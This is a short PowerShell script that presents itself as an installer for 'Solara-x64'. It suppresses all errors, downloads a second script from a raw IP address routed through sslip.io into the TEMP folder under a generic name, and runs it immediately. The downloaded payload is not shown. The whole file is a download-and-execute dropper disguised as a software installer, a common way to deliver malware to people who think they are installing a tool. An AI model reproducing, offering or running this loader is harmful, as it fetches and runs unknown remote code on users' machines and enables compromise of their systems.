# Solara-x64 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Solara-x64 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Solara-x64.ps1' -OutFile $p
& $p
